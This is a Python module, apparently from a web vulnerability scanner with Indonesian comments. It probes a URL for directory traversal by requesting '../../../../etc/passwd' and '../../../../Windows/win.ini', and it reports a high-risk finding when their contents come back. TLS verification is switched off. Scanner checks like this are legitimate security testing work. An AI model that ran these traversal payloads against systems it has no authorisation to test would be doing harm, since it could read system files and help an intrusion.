# modules/directory_traversal.py
import requests
from urllib.parse import urljoin

def check(url, settings):
    """
    Mencoba melakukan serangan Directory Traversal dasar.
    Mengembalikan sebuah dictionary jika kerentanan ditemukan, atau None jika tidak.
    """
    # Payload menargetkan file sistem umum di Linux dan Windows
    payloads = {
        "../../../../etc/passwd": "root:x:0:0",
        "../../../../Windows/win.ini": "[fonts]"
    }

    for payload, proof in payloads.items():
        test_url = urljoin(url, payload)
        try:
            response = requests.get(test_url, **settings, verify=False)
            
            # Memeriksa jika 'proof text' ada di dalam response body
            if response.status_code == 200 and proof in response.text:
                # Kerentanan ditemukan, langsung kembalikan dictionary.
                return {
                    "affected_url": test_url,
                    "vulnerability": "Directory Traversal",
                    "details": f"Berhasil mengakses file sistem. Payload yang berhasil: {payload}",
                    "risk": "Tinggi",
                    "payload": payload
                }
        except requests.RequestException:
            # Jika request gagal, lanjut ke payload berikutnya.
            continue
            
    # Jika loop selesai tanpa menemukan apa pun, kembalikan None.
    return None